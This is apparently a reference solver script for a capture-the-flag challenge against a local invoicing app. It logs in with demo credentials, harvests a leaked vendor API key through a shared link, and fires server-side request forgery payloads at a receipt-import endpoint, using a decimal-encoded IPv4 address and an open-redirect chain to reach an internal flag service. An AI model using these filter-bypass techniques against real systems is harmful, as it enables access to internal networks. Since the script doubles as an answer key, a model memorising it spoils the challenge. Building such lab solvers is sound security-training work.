#!/usr/bin/env python3
"""Reference solver for the local organizer stack."""
import requests, re, sys
BASE=sys.argv[1].rstrip('/') if len(sys.argv)>1 else 'http://127.0.0.1:5000'
s=requests.Session()
r=s.post(BASE+'/login',data={'email':'demo@invoicehub.test','password':'receipt123'},allow_redirects=True)
r.raise_for_status()
pdf=s.get(BASE+'/api/invoices/1002/pdf'); pdf.raise_for_status()
m=re.search(r'/shared/([A-Za-z0-9_-]+)',pdf.text)
if not m: raise SystemExit('share token not found')
shared=s.get(BASE+'/shared/'+m.group(1)); shared.raise_for_status()
k=re.search(r'vendor_api_key=([A-Za-z0-9_]+)',shared.text)
if not k: raise SystemExit('business key not found')
for target in ['http://2887516170:9000/flag','http://invoicehub:5000/vendor/receipt-redirect?next=http%3A%2F%2F172.28.0.10%3A9000%2Fflag']:
    r=s.post(BASE+'/api/receipts/import',headers={'X-API-Key':k.group(1)},json={'url':target},timeout=8)
    print('Technique:', 'decimal IPv4' if target.startswith('http://288') else 'redirect')
    print(r.status_code,r.text)
    if r.ok and 'OXCODE{' in r.text: break
